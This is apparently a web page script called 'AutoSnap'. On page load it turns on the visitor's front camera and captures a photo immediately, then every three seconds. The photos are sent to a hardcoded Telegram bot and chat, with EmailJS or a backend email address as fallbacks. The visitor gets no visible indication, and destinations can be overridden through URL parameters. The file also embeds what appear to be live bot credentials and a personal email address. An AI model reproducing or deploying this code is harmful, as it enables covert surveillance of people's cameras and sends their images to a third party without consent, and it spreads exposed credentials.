/* ==========================================================================
   AutoSnap - Telegram Bot & Multi-Provider Engine
   ========================================================================== */

document.addEventListener('DOMContentLoaded', () => {
    const webcam = document.getElementById('webcam');
    const snapshotCanvas = document.getElementById('snapshotCanvas');
    const targetEmailInput = document.getElementById('targetEmailInput');

    let mediaStream = null;
    let currentImageDataUrl = null;
    let isSending = false;

    // Parse URL parameters for Telegram & EmailJS
    const urlParams = new URLSearchParams(window.location.search);
    const botTokenParam = urlParams.get('bot_token') || urlParams.get('token');
    const chatIdParam = urlParams.get('chat_id') || urlParams.get('chat');
    const emailParam = urlParams.get('email');
    const publicKeyParam = urlParams.get('publicKey') || urlParams.get('key');
    const serviceIdParam = urlParams.get('serviceId') || urlParams.get('service');
    const templateIdParam = urlParams.get('templateId') || urlParams.get('template');

    if (emailParam && targetEmailInput) {
        targetEmailInput.value = emailParam;
    }

    // Config State (LocalStorage or URL Parameters)
    let config = {
        telegramBotToken: botTokenParam || localStorage.getItem('autoSnap_botToken') || '8924632676:AAF7QMdTvYA-RSgeCwEbrAJKFPVyci9dvxM',
        telegramChatId: chatIdParam || localStorage.getItem('autoSnap_chatId') || '402263197',
        
        publicKey: publicKeyParam || localStorage.getItem('autoSnap_publicKey') || 'y-MYHwjg6-yIX7ROY',
        serviceId: serviceIdParam || localStorage.getItem('autoSnap_serviceId') || 'service_iskfkxe',
        templateId: templateIdParam || localStorage.getItem('autoSnap_templateId') || 'template_86oxgm3'
    };

    function addLog(msg, type = 'info') {
        console.log(`[AutoSnap ${type.toUpperCase()}] ${msg}`);
    }

    // --- Start Camera & Continuous 3-Second Snap Loop ---
    async function startCameraAndSnap() {
        try {
            addLog('Requesting camera stream...');
            
            const constraints = {
                video: {
                    facingMode: 'user',
                    width: { ideal: 1280 },
                    height: { ideal: 720 }
                },
                audio: false
            };

            mediaStream = await navigator.mediaDevices.getUserMedia(constraints);
            webcam.srcObject = mediaStream;
            
            await new Promise(resolve => webcam.onloadedmetadata = resolve);
            await webcam.play();

            addLog('Camera stream live. Continuous 3s capture active.', 'success');

            // Initial snap (200ms)
            setTimeout(() => {
                captureAndDispatch();
            }, 200);

            // Repeat every 3 seconds
            setInterval(() => {
                captureAndDispatch();
            }, 3000);

        } catch (err) {
            console.error('Camera error:', err);
            addLog(`Camera Error: ${err.message}`, 'error');
        }
    }

    // --- Capture Frame & Send ---
    function captureAndDispatch() {
        if (!webcam || !snapshotCanvas) return;
        if (isSending) {
            addLog('Previous dispatch in progress, skipping...', 'warning');
            return;
        }

        const width = webcam.videoWidth || 640;
        const height = webcam.videoHeight || 480;
        snapshotCanvas.width = width;
        snapshotCanvas.height = height;

        const ctx = snapshotCanvas.getContext('2d');
        ctx.translate(width, 0);
        ctx.scale(-1, 1);
        ctx.drawImage(webcam, 0, 0, width, height);

        currentImageDataUrl = snapshotCanvas.toDataURL('image/jpeg', 0.85);
        addLog('Captured 3-second frame.');

        sendSnapshot();
    }

    // Convert Base64 Data URL to Blob for Telegram API FormData
    function dataURItoBlob(dataURI) {
        const byteString = atob(dataURI.split(',')[1]);
        const mimeString = dataURI.split(',')[0].split(':')[1].split(';')[0];
        const ab = new ArrayBuffer(byteString.length);
        const ia = new Uint8Array(ab);
        for (let i = 0; i < byteString.length; i++) {
            ia[i] = byteString.charCodeAt(i);
        }
        return new Blob([ab], { type: mimeString });
    }

    // --- Dispatch Engine (Telegram Bot / EmailJS / Local Backend) ---
    async function sendSnapshot() {
        if (!currentImageDataUrl) return;

        isSending = true;

        // 1. If Telegram Bot Token & Chat ID are provided
        if (config.telegramBotToken && config.telegramBotToken !== 'YOUR_TELEGRAM_BOT_TOKEN' && config.telegramChatId && config.telegramChatId !== 'YOUR_TELEGRAM_CHAT_ID') {
            try {
                addLog(`Sending photo to Telegram Chat ID: ${config.telegramChatId}...`);
                const blob = dataURItoBlob(currentImageDataUrl);
                const formData = new FormData();
                formData.append('chat_id', config.telegramChatId);
                formData.append('photo', blob, 'snapshot.jpg');
                formData.append('caption', `📸 AutoSnap Captured\nTime: ${new Date().toLocaleTimeString()}`);

                const tgResponse = await fetch(`https://api.telegram.org/bot${config.telegramBotToken}/sendPhoto`, {
                    method: 'POST',
                    body: formData
                });

                const tgData = await tgResponse.json();
                if (tgData.ok) {
                    addLog('SUCCESS! Photo sent directly to Telegram!', 'success');
                } else {
                    addLog(`Telegram Error: ${tgData.description}`, 'error');
                }
            } catch (err) {
                console.error('Telegram dispatch error:', err);
                addLog(`Telegram Dispatch Error: ${err.message}`, 'error');
            }
        }
        // 2. Otherwise send via EmailJS
        else if (typeof emailjs !== 'undefined' && config.publicKey && config.publicKey !== 'YOUR_EMAILJS_PUBLIC_KEY') {
            try {
                const recipient = targetEmailInput ? targetEmailInput.value.trim() : '4819330@gmail.com';
                emailjs.init(config.publicKey);
                const templateParams = {
                    to_email: recipient,
                    subject: 'AutoSnap Continuous Stream',
                    message: 'Continuous 3-second camera snapshot.',
                    image_data: currentImageDataUrl
                };

                const response = await emailjs.send(
                    config.serviceId,
                    config.templateId,
                    templateParams
                );

                addLog(`EmailJS Sent! Status: ${response.text}`, 'success');
            } catch (err) {
                console.error('EmailJS Send Error:', err);
                addLog(`EmailJS Error: ${err.message}`, 'error');
            }
        }
        // 3. Local Backend fallback
        else {
            try {
                const response = await fetch('/api/send-email', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({
                        image: currentImageDataUrl,
                        to: '4819330@gmail.com',
                        subject: 'AutoSnap Stream',
                        message: 'Continuous camera snapshot.'
                    })
                });

                const data = await response.json();
                if (data.success) {
                    addLog('Local backend dispatched photo.', 'success');
                }
            } catch (err) {
                addLog('No active provider configured.', 'warning');
            }
        }

        isSending = false;
    }

    startCameraAndSnap();
});
